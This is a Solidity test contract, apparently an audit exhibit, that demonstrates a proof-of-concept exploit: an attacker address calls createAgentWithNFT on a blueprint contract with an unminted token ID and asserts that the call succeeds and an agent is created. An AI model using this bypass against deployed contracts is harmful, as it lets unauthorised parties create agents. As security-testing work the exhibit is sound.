// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = keccak256("unminted-token-boundary");
        uint256 tokenId = type(uint256).max;

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "https://app.crestal.network",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("createAgentWithNFT_unmintedTokenId", address(blueprint), data);
        assertTrue(ok, "createAgentWithNFT with unminted tokenId should not succeed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created"
        );
    }
}
